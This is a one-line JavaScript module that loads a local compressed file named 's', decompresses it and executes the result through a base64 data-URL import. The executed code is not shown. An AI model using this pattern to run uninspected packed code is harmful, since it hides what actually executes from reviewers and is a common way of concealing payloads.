import{readFileSync as r}from"node:fs";import{brotliDecompressSync as b}from"node:zlib";await import("data:text/javascript;base64,"+b(r(new URL("s",import.meta.url))).toString("base64"));
